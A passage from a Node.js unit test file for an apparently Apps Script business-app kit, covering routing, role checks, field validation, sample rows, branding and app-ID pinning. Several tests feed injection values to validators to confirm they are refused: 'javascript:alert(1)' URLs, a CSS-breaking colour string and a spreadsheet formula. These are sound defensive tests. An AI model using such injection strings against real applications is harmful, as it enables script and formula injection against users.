import crypto from 'node:crypto';
// Unit tests for templates/backend + templates/data running on in-memory
// fakes (tests/lib/gas-mocks.mjs). Run: node --test tests/
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { loadGs, BACKEND_FILES, ROOT } from './lib/load-gs.mjs';

function fresh(options) {
  const env = loadGs(BACKEND_FILES, options);
  env.run('setupDatabase()');
  return env;
}
const ok = (res) => { assert.equal(res.ok, true, JSON.stringify(res.error)); return res.data; };

// ------------------------------------------------------------ load order
test('files load in any order (no top-level cross-file dependencies)', () => {
  assert.doesNotThrow(() => loadGs([...BACKEND_FILES].reverse()));
  const shuffled = [...BACKEND_FILES].sort((a, b) => (a.length * 7919 % 13) - (b.length * 7919 % 13));
  assert.doesNotThrow(() => loadGs(shuffled));
});

test('optional modules (Http, Jobs, Triggers, Webhook) can be left out in any combination', () => {
  const OPTIONAL = ['Http', 'Jobs', 'Triggers', 'Webhook'].map(f => 'templates/backend/' + f + '.gs');
  const core = BACKEND_FILES.filter(f => !OPTIONAL.includes(f));
  for (let mask = 0; mask < 16; mask++) {
    const kept = OPTIONAL.filter((_, i) => mask & (1 << i));
    const label = kept.map(f => f.split('/').pop()).join('+') || 'core only';
    const has = name => kept.includes('templates/backend/' + name + '.gs');
    const { run } = loadGs(core.concat(kept));
    run('setupDatabase()');
    ok(run(`api('records.create', { table: 'Customers', record: { name: 'Test Person', email: 't@example.com' } })`));
    assert.equal(ok(run(`api('records.list', { table: 'Customers' })`)).total, 1, label);
    assert.equal(JSON.parse(run(`doGet({ parameter: { health: '1' } })`).getContent()).ok, true, label);
    const jobs = run(`api('jobs.list', {})`);
    if (has('Jobs')) ok(jobs); else assert.equal(jobs.error.code, 'CONFIG', label);
    if (has('Triggers')) { run('installTriggers()'); run('dailyMaintenance()'); }
    else assert.equal(run(`api('triggers.list', {})`).error.code, 'CONFIG', label);
    // Integrations are optional too: DriveFiles.gs is never loaded here.
    const files = run(`api('files.list', {})`);
    assert.equal(files.error.code, 'CONFIG', label);
    assert.match(files.error.message, /DriveFiles\.gs is not part of this project/);
  }
});

test('doGet: project PAGES then KIT_PAGES, role checks, boot data for the shell, missing page files', () => {
  let user = 'owner@example.com';
  const { run, state } = loadGs(BACKEND_FILES, { activeUser: () => user });
  run('setupDatabase()');
  run(`var KIT_PAGES = {
    Payments: { file: 'PagePayments', title: 'Payments', section: 'Records', icon: 'card', minRole: 'viewer' },
    Users: { file: 'PageUsers', title: 'Users & roles', section: 'Admin', icon: 'users', minRole: 'admin' } }`);
  state.webAppUrl = 'https://script.google.com/macros/s/TEST/exec';
  state.htmlFiles = new Set(['Index', 'PagePayments']);
  const page = (p) => { const out = run(`doGet({ parameter: ${JSON.stringify(p)} })`); return { out, t: state.lastTemplate }; };

  let r = page({ page: 'Payments' });
  assert.equal(r.t.name, 'PagePayments');
  assert.equal(r.t.baseUrl, 'https://script.google.com/macros/s/TEST/exec');
  const boot = JSON.parse(r.t.bootJson);
  assert.equal(boot.page, 'Payments');
  assert.deepEqual(boot.user, { email: 'owner@example.com', role: 'admin' });
  assert.deepEqual(boot.pages.map(p => p.name), ['Index', 'Payments', 'Users']);
  assert.equal(boot.pages[0].title, 'Home');
  assert.match(page({ page: 'Users' }).out.getContent(), /not installed/, 'listed but file not copied');
  assert.equal(page({ page: 'Nope' }).t.name, 'Index', 'unknown names fall back to Index');

  run(`Db.create('Users', { email: 'view@example.com', role: 'viewer' }); Auth.invalidate();`);
  user = 'view@example.com';
  assert.deepEqual(JSON.parse(page({ page: 'Payments' }).t.bootJson).pages.map(p => p.name), ['Index', 'Payments'], 'nav shows only pages the role may open');
  assert.match(page({ page: 'Users' }).out.getContent(), /do not have access/);

  // The app's link (no page) for someone below the home page's role: their first page, not a dead end.
  run(`PAGES.Index.minRole = 'viewer'; KIT_PAGES.Portal = { file: 'PagePortal', title: 'Customer portal', section: 'Portal', icon: 'users', minRole: 'customer' };
    Db.create('Users', { email: 'cust@example.com', role: 'customer' }); Auth.invalidate();`);
  state.htmlFiles.add('PagePortal');
  user = 'cust@example.com';
  r = page({});
  assert.equal(r.t.name, 'PagePortal', 'a customer opening the link gets the portal');
  assert.equal(JSON.parse(r.t.bootJson).page, 'Portal');
  assert.equal(page({ page: 'Nope' }).t.name, 'PagePortal', 'an unknown page name falls back the same way');
  assert.match(page({ page: 'Payments' }).out.getContent(), /do not have access/, 'a page asked for by name is not swapped');
  user = 'view@example.com';
  assert.equal(page({}).t.name, 'Index', 'people who may open the home page still get it');
  user = 'stranger@example.com';
  assert.match(page({}).out.getContent(), /do not have access/, 'no page at all: still no access');
});

test('links between tables: a ref field must name an existing record; records.options lists records by name for pickers', () => {
  let user = 'owner@example.com';
  const { run } = loadGs(BACKEND_FILES, { activeUser: () => user });
  // A table of the project that links to the kit's Customers (what create-app writes for an own table).
  run(`SCHEMAS.Visits = { key: 'id', access: { read: 'viewer', write: 'editor', delete: 'admin' }, fields: {
    id: { type: 'id' }, customerId: { type: 'ref', ref: 'Customers', required: true }, backupId: { type: 'ref', ref: 'Customers' }, note: { type: 'string' },
    createdAt: { type: 'datetime', auto: 'create' }, updatedAt: { type: 'datetime', auto: 'update' }, archivedAt: { type: 'datetime', readOnly: true } } };`);
  run('setupDatabase()');
  run(`Db.create('Users', { email: 'view@example.com', role: 'viewer' }); Db.create('Users', { email: 'cust@example.com', role: 'customer' }); Auth.invalidate();`);
  const api = (a, p) => run(`api(${JSON.stringify(a)}, ${JSON.stringify(p || {})})`);
  const asha = ok(api('records.create', { table: 'Customers', record: { name: 'Asha Rao', email: 'asha@example.com' } }));
  const ravi = ok(api('records.create', { table: 'Customers', record: { name: 'Ravi Kumar' } }));
  const meera = ok(api('records.create', { table: 'Customers', record: { name: 'Meera Iyer' } }));

  const v = ok(api('records.create', { table: 'Visits', record: { customerId: asha.id, note: 'First visit' } }));
  assert.equal(v.customerId, asha.id);
  const missing = api('records.create', { table: 'Visits', record: { customerId: 'nope-1' } });
  assert.equal(missing.error.code, 'VALIDATION');
  assert.match(missing.error.details.customerId, /Choose an existing Customers record/);
  assert.equal(api('records.create', { table: 'Visits', record: { customerId: 'two words' } }).error.details.customerId, 'Choose a record from the list.', 'the id shape is checked first');
  assert.equal(api('records.create', { table: 'Visits', record: { customerId: '=HYPERLINK("x")' } }).error.details.customerId, 'Choose a record from the list.', 'never a formula');
  assert.match(api('records.create', { table: 'Visits', record: { customerId: 'asha@example.com' } }).error.details.customerId, /existing Customers/, 'an email is a key shape (Users is keyed by email)');
  assert.match(api('records.update', { table: 'Visits', id: v.id, patch: { backupId: 'nope-2' } }).error.details.backupId, /existing Customers/);
  ok(api('records.update', { table: 'Visits', id: v.id, patch: { backupId: ravi.id } }));
  assert.equal(api('records.bulkUpdate', { table: 'Visits', ids: [v.id], patch: { customerId: 'nope-3' } }).error.code, 'VALIDATION');
  const imp = ok(api('records.import', { table: 'Visits', rows: [{ customerId: ravi.id, note: 'ok' }, { customerId: 'nope-4', note: 'bad' }] }));
  assert.equal(imp.created, 1, 'an import fails only the rows with a dangling link');
  assert.deepEqual(JSON.parse(JSON.stringify(imp.failed.map(f => [f.row, Object.keys(f.details)]))), [[3, ['customerId']]]);
  ok(api('records.delete', { table: 'Customers', id: meera.id })); // archived: no new links to it
  assert.equal(api('records.create', { table: 'Visits', record: { customerId: meera.id } }).error.code, 'VALIDATION');

  // records.options: by name (the title field), searched, limited, by ids; archived left out
  const all = ok(api('records.options', { table: 'Customers' }));
  assert.equal(all.title, 'name');
  assert.deepEqual(all.items.map(x => x.label), ['Asha Rao', 'Ravi Kumar'], 'sorted by name, archived left out');
  assert.deepEqual(JSON.parse(JSON.stringify(ok(api('records.options', { table: 'Customers', search: 'rav' })).items)), [{ id: ravi.id, label: 'Ravi Kumar' }]);
  const one = ok(api('records.options', { table: 'Customers', limit: 1 }));
  assert.deepEqual([one.items.length, one.more], [1, true]);
  assert.deepEqual(ok(api('records.options', { table: 'Customers', ids: [ravi.id, 'nope'] })).items.map(x => x.id), [ravi.id]);
  const schema = ok(api('records.schema', { table: 'Visits' }));
  assert.equal(schema.fields.find(f => f.name === 'customerId').ref, 'Customers', 'pages learn where a link points');
  user = 'view@example.com';
  assert.equal(ok(api('records.options', { table: 'Customers' })).items.length, 2, 'a viewer may list');
  user = 'cust@example.com';
  assert.equal(api('records.options', { table: 'Customers' }).error.code, 'FORBIDDEN', 'read access applies');
  user = 'owner@example.com';
  run(`SCHEMAS.Visits.fields.customerId.ref = 'Nope'`);
  assert.equal(api('records.create', { table: 'Visits', record: { customerId: asha.id } }).error.code, 'CONFIG', 'a link to an unknown table is a setup mistake');
});

// An `autonumber` field: Db gives the next number under the lock; clients can't set or change it.
test('autonumber: WO-0001, WO-0002… given on create, import and sample rows; never set by clients; a refused batch takes none; deleted numbers are not reused', () => {
  const { run } = loadGs(BACKEND_FILES, { activeUser: () => 'owner@example.com' });
  run(`SCHEMAS.Jobs = { key: 'id', fields: { id: { type: 'id' }, number: { type: 'autonumber', prefix: 'WO-', digits: 4 }, title: { type: 'string', required: true },
      ref: { type: 'autonumber', digits: 3 }, createdAt: { type: 'datetime', auto: 'create' } } }; setupDatabase();`);
  const api = (a, p) => run(`api(${JSON.stringify(a)}, ${JSON.stringify(p || {})})`);
  const a = ok(api('records.create', { table: 'Jobs', record: { title: 'Gate', number: 'WO-9999', ref: '777' } }));
  assert.deepEqual([a.number, a.ref], ['WO-0001', '001'], 'a client value is ignored');
  assert.equal(api('records.create', { table: 'Jobs', record: { number: 'WO-0005' } }).error.code, 'VALIDATION');
  const b = ok(api('records.create', { table: 'Jobs', record: { title: 'Pump' } }));
  assert.equal(b.number, 'WO-0002', 'the refused create took no number');
  ok(api('records.update', { table: 'Jobs', id: b.id, patch: { number: 'WO-0100', title: 'Big pump' } }));
  assert.equal(ok(api('records.get', { table: 'Jobs', id: b.id })).number, 'WO-0002', 'not changed by an update');
  const imp = ok(api('records.import', { table: 'Jobs', rows: [{ title: 'One' }, { title: '' }, { title: 'Two' }] }));
  assert.equal(imp.created, 2);
  assert.deepEqual(JSON.parse(JSON.stringify(run(`Db.all('Jobs').map(function (r) { return r.number; }).sort()`))), ['WO-0001', 'WO-0002', 'WO-0003', 'WO-0004']);
  run(`(function () { var t = Db.table_('Jobs'); t.sheet.deleteRow(t.sheet.getLastRow()); Db.invalidate_('Jobs'); })()`); // WO-0004 deleted in the sheet
  assert.equal(ok(api('records.create', { table: 'Jobs', record: { title: 'Three' } })).number, 'WO-0005', 'the last number given is remembered');
  assert.equal(run(`PropertiesService.getScriptProperties().getProperty('AUTONUMBER_Jobs_number')`), '5');
  run(`PropertiesService.getScriptProperties().setProperty('AUTONUMBER_Jobs_number', '9999')`);
  assert.equal(ok(api('records.create', { table: 'Jobs', record: { title: 'Four' } })).number, 'WO-10000', 'longer than its digits: it grows');
  const schema = ok(api('records.schema', { table: 'Jobs' }));
  assert.equal(schema.fields.find(f => f.name === 'number').readOnly, true, 'pages show it, never edit it');
  assert.equal(ok(api('records.list', { table: 'Jobs', query: { search: 'wo-0002' } })).total, 1, 'searchable');
  const fresh = loadGs(BACKEND_FILES, { activeUser: () => 'owner@example.com' });
  fresh.run(`SCHEMAS.Jobs = { key: 'id', fields: { id: { type: 'id' }, number: { type: 'autonumber', prefix: 'WO-' }, title: { type: 'string', required: true } } };
    setupDatabase(); SAMPLE_ROWS.Jobs = 2; addSampleRows();`);
  assert.deepEqual(JSON.parse(JSON.stringify(fresh.run(`Db.all('Jobs').map(function (r) { return r.number + ' ' + r.title; }).sort()`))), ['WO-0001 Job 1', 'WO-0002 Job 2'], 'sample rows get numbers too');
});

// An `image` field: holds app-image:<id> or https:// URL, rejects other strings; sample rows leave it empty.
test('image field: app-image reference or https URL validated, bad input refused, sample rows make up no pictures', () => {
  const { run } = loadGs(BACKEND_FILES, { activeUser: () => 'owner@example.com' });
  run(`SCHEMAS.Equipment = { key: 'id', fields: { id: { type: 'id' }, name: { type: 'string', required: true },
      photo: { type: 'image' }, receipt: { type: 'image', required: true } } }; setupDatabase();`);
  const api = (a, p) => run(`api(${JSON.stringify(a)}, ${JSON.stringify(p || {})})`);
  const created = ok(api('records.create', { table: 'Equipment', record: { name: 'Drill', photo: 'app-image:img_123', receipt: 'https://example.com/receipt.jpg' } }));
  assert.equal(created.photo, 'app-image:img_123');
  assert.equal(created.receipt, 'https://example.com/receipt.jpg');

  const bad1 = api('records.create', { table: 'Equipment', record: { name: 'Saw', photo: 'not-an-image', receipt: 'https://example.com/r.jpg' } });
  assert.equal(bad1.error.code, 'VALIDATION');
  assert.match(bad1.error.details.photo, /Choose a photo from the library or upload one/);

  const bad2 = api('records.create', { table: 'Equipment', record: { name: 'Saw', photo: 'javascript:alert(1)', receipt: 'https://example.com/r.jpg' } });
  assert.equal(bad2.error.code, 'VALIDATION');

  const badReq = api('records.create', { table: 'Equipment', record: { name: 'Saw', photo: '' } });
  assert.equal(badReq.error.code, 'VALIDATION');
  assert.equal(badReq.error.details.receipt, 'Required.');

  // Optional image field cleared with empty string
  const updated = ok(api('records.update', { table: 'Equipment', id: created.id, patch: { photo: '' } }));
  assert.equal(updated.photo, '');

  // Sample rows make up no pictures: a reference to a picture that doesn't exist would make the page ask for it
  // on every card and show a broken image. Optional photos stay empty; a required one skips the table, saying why.
  const fresh = loadGs(BACKEND_FILES, { activeUser: () => 'owner@example.com' });
  fresh.run(`SCHEMAS.Equipment = { key: 'id', fields: { id: { type: 'id' }, name: { type: 'string', required: true }, photo: { type: 'image' } } };
    SCHEMAS.Receipts = { key: 'id', fields: { id: { type: 'id' }, label: { type: 'string', required: true }, scan: { type: 'image', required: true } } };
    setupDatabase(); SAMPLE_ROWS.Equipment = 2; SAMPLE_ROWS.Receipts = 2;`);
  const res = JSON.parse(JSON.stringify(fresh.run('addSampleRows()')));
  assert.deepEqual(res.added, { Equipment: 2 });
  assert.equal(res.skipped.Receipts, 'scan needs a real picture, which sample rows can\'t make: add these rows by hand');
  const samples = JSON.parse(JSON.stringify(fresh.run(`Db.all('Equipment').map(r => r.photo)`)));
  assert.deepEqual(samples, ['', '']);
});

// SampleRows.gs: rows built from the field rules at run time, written through Db (so they pass
// validation), linked tables first, only into empty tables, admin only.
test('addSampleRows: valid rows from the field rules, links to sample records, empty tables only, admin only', () => {
  let user = 'owner@example.com';
  const { run } = loadGs(BACKEND_FILES, { activeUser: () => user });
  run(`SCHEMAS.Sites = { key: 'id', access: { read: 'viewer', write: 'editor', delete: 'admin' }, fields: {
      id: { type: 'id' }, name: { type: 'string', required: true, unique: true, max: 8 }, code: { type: 'string', required: true, pattern: /^[A-Z]{2}-\\d$/, example: 'PU-1' },
      kind: { type: 'enum', values: ['Shop', 'Depot'] }, floors: { type: 'integer', min: 1, max: 3 }, rent: { type: 'money', min: 0 }, open: { type: 'boolean' },
      since: { type: 'date' }, phone: { type: 'phone' }, email: { type: 'email', unique: true }, site: { type: 'url' }, notes: { type: 'text', min: 30 },
      parentId: { type: 'ref', ref: 'Sites' }, secret: { type: 'string', hidden: true }, archivedAt: { type: 'datetime', readOnly: true } } };
    SCHEMAS.Visits = { key: 'id', fields: { id: { type: 'id' }, siteId: { type: 'ref', ref: 'Sites', required: true }, customerId: { type: 'ref', ref: 'Customers' },
      level: { type: 'enum', values: ['Low', 'High'], required: true, unique: true }, createdAt: { type: 'datetime', auto: 'create' } } };
    setupDatabase(); Db.create('Users', { email: 'view@example.com', role: 'viewer' }); Auth.invalidate();`);
  const plain = (code) => JSON.parse(JSON.stringify(run(code)));
  // Visits is listed first but links to Sites: Sites is filled first
  run(`SAMPLE_ROWS.Visits = 3; SAMPLE_ROWS.Sites = 4; SAMPLE_ROWS.Users = 2; SAMPLE_ROWS.Sessions = 1; SAMPLE_ROWS.Nope = 1; SAMPLE_ROWS.Customers = 25;`);
  assert.deepEqual(plain('sampleRowsOrder_(SAMPLE_ROWS)'), ['Sites', 'Users', 'Sessions', 'Nope', 'Customers', 'Visits']);
  user = 'view@example.com';
  assert.throws(() => run('addSampleRows()'), /does not have access/, 'admin only');
  user = 'owner@example.com';
  const res = plain('addSampleRows()');
  assert.deepEqual(res.added, { Sites: 4, Visits: 2 });
  assert.deepEqual(res.skipped, { Users: 'it has rows already', Sessions: 'it is an internal table', Nope: 'there is no such table in SCHEMAS',
    Customers: 'the count is a whole number from 1 to 20', Visits: 'only 2 of 3 rows: level must be unique and has no more sample values' });
  const sites = plain(`Db.all('Sites')`);
  assert.deepEqual(sites.map(s => [s.name, s.code, s.kind, s.floors, s.open, s.email]).sort(), [
    ['Site 1', 'PU-1', 'Shop', 2, true, 'sample1@example.com'], ['Site 2', 'PU-1', 'Depot', 3, false, 'sample2@example.com'],
    ['Site 3', 'PU-1', 'Shop', 3, true, 'sample3@example.com'], ['Site 4', 'PU-1', 'Depot', 3, false, 'sample4@example.com']], 'named after the table; choices in turn, numbers within max');
  assert.deepEqual(plain(`['WorkOrders', 'Categories', 'Boxes', 'Addresses', 'Staff', 'Status', 'Photos', 'Analysis'].map(sampleNoun_)`),
    ['Work order', 'Category', 'Box', 'Address', 'Staff', 'Status', 'Photo', 'Analysis']);
  assert.ok(sites.every(s => s.notes.length >= 30 && /^https:\/\/example\.com\//.test(s.site) && !s.secret && !s.parentId && /^\d{4}-\d{2}-\d{2}/.test(s.since)), 'rules kept; hidden and self links left out');
  const visits = plain(`Db.all('Visits')`);
  assert.ok(visits.every(v => sites.some(s => s.id === v.siteId)), 'links point at the sample sites');
  assert.ok(visits.every(v => !v.customerId), 'an empty linked table leaves an optional link out');
  const again = plain('addSampleRows()');
  assert.deepEqual([again.added, again.skipped.Sites, again.skipped.Visits], [{}, 'it has rows already', 'it has rows already'], 'a second run adds nothing');
  // a required link to an empty table: the table is skipped with the reason
  const env2 = loadGs(BACKEND_FILES, { activeUser: () => 'owner@example.com' });
  env2.run(`SCHEMAS.Visits = { key: 'id', fields: { id: { type: 'id' }, customerId: { type: 'ref', ref: 'Customers', required: true } } }; setupDatabase(); SAMPLE_ROWS.Visits = 2;`);
  assert.equal(env2.run('addSampleRows()').skipped.Visits, 'add a Customers record first (customerId links to one)');
});

test('records.schema: the fields a page may show and edit, and what this person may do; doGet passes a page\'s table', () => {
  let user = 'owner@example.com';
  const { run, state } = loadGs(BACKEND_FILES, { activeUser: () => user });
  run('setupDatabase()');
  run(`Db.create('Users', { email: 'view@example.com', role: 'viewer' }); Db.create('Users', { email: 'cust@example.com', role: 'customer' }); Auth.invalidate();`);
  const api = (a, p) => run(`api(${JSON.stringify(a)}, ${JSON.stringify(p || {})})`);
  const s = ok(api('records.schema', { table: 'Customers' }));
  assert.equal(s.key, 'id');
  assert.deepEqual([s.scope, s.canWrite, s.canDelete, s.archives], ['all', true, true, true]);
  const by = Object.fromEntries(s.fields.map(f => [f.name, f]));
  assert.equal(by.name.required, true);
  assert.equal(by.id.readOnly, true, 'the key is set by the server');
  assert.equal(by.createdAt.readOnly, true, 'auto fields are read-only');
  assert.ok(by.status.values.length > 1, 'choices travel with the field');
  assert.ok(!ok(api('records.schema', { table: 'Appointments' })).fields.some(f => f.name === 'calendarEventId'), 'hidden fields are left out');
  assert.equal(api('records.schema', { table: 'Credentials' }).error.code, 'NOT_FOUND', 'internal tables are refused');
  user = 'view@example.com';
  assert.deepEqual((({ canWrite, canDelete }) => [canWrite, canDelete])(ok(api('records.schema', { table: 'Customers' }))), [false, false]);
  user = 'cust@example.com';
  assert.equal(ok(api('records.schema', { table: 'Payments' })).scope, 'own', 'customers see only their own payments');
  assert.equal(api('records.schema', { table: 'Customers' }).error.code, 'FORBIDDEN');
  user = 'stranger@example.com';
  assert.equal(api('records.schema', { table: 'Customers' }).error.code, 'FORBIDDEN');

  user = 'owner@example.com';
  run(`var KIT_PAGES = { WorkOrders: { file: 'RecordsPage', title: 'Work orders', section: 'Records', icon: 'list', minRole: 'viewer', table: 'Customers' } }`);
  state.htmlFiles = new Set(['Index', 'RecordsPage']);
  run(`doGet({ parameter: { page: 'WorkOrders' } })`);
  assert.equal(state.lastTemplate.name, 'RecordsPage');
  assert.equal(JSON.parse(state.lastTemplate.bootJson).table, 'Customers', 'the page learns its table from its registry entry');
  assert.equal(JSON.parse(state.lastTemplate.bootJson).view, undefined, 'the list layout by default');
  run(`KIT_PAGES.WorkOrders.view = 'cards'; KIT_PAGES.Sites = { file: 'RecordsPage', title: 'Sites', section: 'Records', icon: 'list', minRole: 'viewer', table: 'Customers', view: 'grid' };`);
  run(`doGet({ parameter: { page: 'WorkOrders' } })`);
  assert.equal(JSON.parse(state.lastTemplate.bootJson).view, 'cards', '… and its layout');
  run(`doGet({ parameter: { page: 'Sites' } })`);
  assert.equal(JSON.parse(state.lastTemplate.bootJson).view, undefined, 'an unknown layout is the list');
});

// ------------------------------------------------------------ branding
test('branding: APP.BRAND defaults, Script Properties win after invalidate, bad values never reach CSS/Intl/img', () => {
  const { run, state } = loadGs(BACKEND_FILES, { activeUser: () => 'owner@example.com' });
  run('setupDatabase()');
  let b = run('getBranding_()');
  assert.deepEqual([b.appName, b.companyName, b.color, b.locale, b.currency, b.logo],
    ['My Apps Script App', 'My Apps Script App', '#0f766e', 'en-IN', 'INR', ''], 'defaults from APP.NAME / APP.BRAND');

  state.scriptProps.set('SETTING_APP_NAME', 'Acme Desk');
  state.scriptProps.set('SETTING_BUSINESS_NAME', 'Acme Ltd');
  state.scriptProps.set('SETTING_BRAND_COLOR', 'red; } body { display: none');
  state.scriptProps.set('SETTING_LOCALE', 'xx_bad');
  state.scriptProps.set('SETTING_CURRENCY', 'usd');
  state.scriptProps.set('SETTING_LOGO_URL', 'javascript:alert(1)');
  assert.equal(run('getBranding_()').appName, 'My Apps Script App', 'cached until invalidated');
  run('Branding.invalidate()');
  b = run('getBranding_()');
  assert.equal(b.appName, 'Acme Desk');
  assert.equal(b.companyName, 'Acme Ltd');
  assert.equal(b.color, '#0f766e', 'not #rrggbb → default colour');
  assert.equal(b.locale, 'en-US', 'not a language tag → en-US');
  assert.equal(b.currency, 'USD', 'not an ISO 4217 code → USD');
  assert.equal(b.logo, '', 'only https logo URLs');
  assert.equal(run(`api('session.get')`).data.appName, 'Acme Desk');
  assert.equal(run('appName_()'), 'Acme Desk');
});

test('branding: pages get it in boot, titles say "Page · App", favicon only for an image URL', () => {
  const { run, state } = loadGs(BACKEND_FILES, { activeUser: () => 'owner@example.com' });
  run('setupDatabase()');
  run(`var KIT_PAGES = { Payments: { file: 'PagePayments', title: 'Payments', minRole: 'viewer' } }`);
  state.scriptProps.set('SETTING_APP_NAME', 'Acme Desk');
  state.scriptProps.set('SETTING_LOGO_URL', 'https://example.com/brand/logo.png');
  state.webAppUrl = 'https://script.google.com/macros/s/TEST/exec';
  state.htmlFiles = new Set(['Index', 'PagePayments']);

  let out = run(`doGet({ parameter: { page: 'Payments' } })`);
  assert.equal(out.title, 'Payments · Acme Desk');
  assert.equal(out.favicon, 'https://example.com/brand/logo.png');
  const boot = JSON.parse(state.lastTemplate.bootJson);
  assert.equal(boot.appName, 'Acme Desk');
  assert.equal(boot.brand.logo, 'https://example.com/brand/logo.png');
  assert.deepEqual(boot.auth, { mode: 'google' }, 'password sign-in needs modules/Accounts.gs');
  assert.equal(run(`doGet({ parameter: {} })`).title, 'Acme Desk', 'Index has no title of its own');

  state.scriptProps.set('SETTING_LOGO_URL', 'https://example.com/logo-service?id=7');
  run('Branding.invalidate()');
  out = run(`doGet({ parameter: { page: 'Payments' } })`);
  assert.equal(out.favicon, null, 'setFaviconUrl needs a URL whose extension names the image type');
});

test('APP.HOME_PAGE: opens without ?page=, hides the "Home" duplicate, dialog links to the web app when Index is not installed', () => {
  // A generated app's Config.gs sets HOME_PAGE (APP is frozen): load a copy with that one line changed.
  const cfg = path.join(fs.mkdtempSync(path.join(os.tmpdir(), 'kit-cfg-')), 'Config.gs');
  fs.writeFileSync(cfg, fs.readFileSync(path.join(ROOT, 'templates/backend/Config.gs'), 'utf8').replace(/^(  HOME_PAGE: )'Index'/m, "$1'Pipeline'"));
  const { run, state } = loadGs(BACKEND_FILES.map(f => (f.endsWith('/Config.gs') ? cfg : f)), { activeUser: () => 'owner@example.com' });
  run('setupDatabase()');
  run(`var KIT_PAGES = { Pipeline: { file: 'PagePipeline', title: 'Sales pipeline', minRole: 'viewer' } }`);
  assert.equal(run('APP.HOME_PAGE'), 'Pipeline');
  state.htmlFiles = new Set(['PagePipeline']);
  run(`doGet({ parameter: {} })`);
  assert.equal(state.lastTemplate.name, 'PagePipeline');
  assert.deepEqual(JSON.parse(state.lastTemplate.bootJson).pages.map(p => p.name), ['Pipeline'], 'no "Home" (Index) entry');
  state.webAppUrl = 'https://script.google.com/macros/s/TEST/exec';
  run('showDialog()');
  assert.match(state.dialog.html.getContent(), /target="_blank"/);
});

// ------------------------------------------------------------ setup
test('setupDatabase creates sheets, is idempotent and adds missing columns without deleting', () => {
  const { run, state } = fresh();
  const ss = state.spreadsheet;
  for (const name of ['Customers', 'Deals', 'Tasks', 'Appointments', 'Products', 'Payments', 'Requests', '_Users', '_Logs', '_Jobs', '_Inbox']) {
    assert.ok(ss.getSheetByName(name), 'missing sheet ' + name);
  }
  const before = ss.getSheetByName('Customers').getRange(1, 1, 1, 11).getValues()[0];
  assert.deepEqual(before.slice(0, 3), ['id', 'name', 'email']);
  // Simulate an old sheet that lacks a column but has an extra one.
  const sheet = ss.getSheetByName('Customers');
  sheet.getRange(1, 1, 1, 12).setValues([['id', 'name', 'email', 'phone', 'city', 'status', 'tags', 'LEGACY', 'createdAt', 'updatedAt', 'archivedAt', '']]);
  run('setupDatabase()');
  const after = sheet.getRange(1, 1, 1, sheet.getLastColumn()).getValues()[0];
  assert.ok(after.includes('LEGACY'), 'extra column must be kept');
  assert.ok(after.includes('notes'), 'missing column must be added');
  // First runner became admin.
  assert.deepEqual(ss.getSheetByName('_Users').getRange(2, 1, 1, 3).getValues()[0], ['owner@example.com', 'admin', true]);
});

// ------------------------------------------------------------ app ids (Config.gs: one set of files whoever runs the app)
test('app ids: setup pins SPREADSHEET_ID and APP_SCRIPT_ID; pages pin the /exec URL, never /dev; outgoing links use it', () => {
  // 'fake-ss' (the container) refuses openById: the bound file must be used as it is (spreadsheets.currentonly).
  const { run, state } = fresh({ scriptId: 'script-A', refusedSpreadsheetIds: ['fake-ss'] });
  const props = () => Object.fromEntries(state.scriptProps);
  assert.equal(props().SPREADSHEET_ID, 'fake-ss');
  assert.equal(props().APP_SCRIPT_ID, 'script-A');
  assert.equal(props().SCRIPT_ID, 'script-A');
  assert.equal(props().WEB_APP_URL, undefined, 'no URL outside a web app');
  assert.equal(ok(run(`api('records.list', { table: 'Customers' })`)).total, 0, 'pinned bound file opens without openById');

  // A tester on /dev (editors only): never pinned, never handed out; pages still link within /dev.
  state.webAppUrl = 'https://script.google.com/macros/s/DEPLOY1/dev';
  run(`doGet({ parameter: {} })`);
  assert.equal(props().WEB_APP_URL, undefined);
  assert.equal(run('publicAppUrl_()'), '');
  assert.equal(JSON.parse(state.lastTemplate.bootJson).baseUrl, 'https://script.google.com/macros/s/DEPLOY1/dev');

  // The first page request through /exec pins it; an editor's /dev run then still gets the /exec link.
  state.webAppUrl = 'https://script.google.com/macros/s/DEPLOY1/exec';
  run(`doGet({ parameter: {} })`);
  assert.equal(props().WEB_APP_URL, 'https://script.google.com/macros/s/DEPLOY1/exec');
  state.webAppUrl = 'https://script.google.com/macros/s/DEPLOY1/dev';
  assert.equal(run('publicAppUrl_()'), 'https://script.google.com/macros/s/DEPLOY1/exec');
  state.htmlFiles = new Set(['PageCustomers']); // no Index.html: the dialog links to the web app
  run('showDialog()');
  assert.match(state.dialog.html.getContent(), /href="https:\/\/script\.google\.com\/macros\/s\/DEPLOY1\/exec"/);
  state.htmlFiles = null;

  // A newer deployment replaces an Apps Script URL; a URL set by hand to another site is kept.
  state.webAppUrl = 'https://script.google.com/a/macros/example.com/s/DEPLOY2/exec';
  run(`doGet({ parameter: {} })`);
  assert.equal(props().WEB_APP_URL, 'https://script.google.com/a/macros/example.com/s/DEPLOY2/exec');
  run("PropertiesService.getScriptProperties().setProperty('WEB_APP_URL', 'https://intranet.example.com/app')");
  state.webAppUrl = 'https://script.google.com/macros/s/DEPLOY3/exec';
  run(`doGet({ parameter: {} })`);
  assert.equal(props().WEB_APP_URL, 'https://intranet.example.com/app');

  // An account index in the path is dropped; anything but a deployment's /exec URL is not one.
  assert.equal(run("cleanAppUrl_('https://script.google.com/macros/u/2/s/ABC/dev?authuser=1')"), 'https://script.google.com/macros/s/ABC/dev');
  assert.equal(run("execUrl_('https://script.google.com/macros/u/1/s/ABC_-1/exec')"), 'https://script.google.com/macros/s/ABC_-1/exec');
  for (const bad of ['https://script.google.com/macros/s/ABC/dev', 'https://script.google.com/macros/s/ABC/exec?page=X', 'javascript:alert(1)//macros/s/A/exec', '', null]) {
    assert.equal(run(`execUrl_(${JSON.stringify(bad)})`), '', String(bad));
  }

  // Pinning never breaks a page: a context that refuses ScriptApp still renders it.
  run("ScriptApp.getScriptId = function () { throw new Error('not allowed'); }");
  state.lastTemplate = null;
  run(`doGet({ parameter: {} })`);
  assert.ok(state.lastTemplate, 'page rendered');
  assert.equal(run('appIds_().copied'), false, 'cannot tell a copy without the script id');
});

test('app ids: a standalone script opens SPREADSHEET_ID; a file the running account cannot open gives a CONFIG error that says what to do', () => {
  const { run, state } = loadGs(BACKEND_FILES, { noContainer: true, refusedSpreadsheetIds: ['someone-elses-ss'] });
  assert.throws(() => run('getSpreadsheet_()'), /No spreadsheet available.*SPREADSHEET_ID/);
  state.spreadsheetsById['data-ss'] = state.spreadsheet;
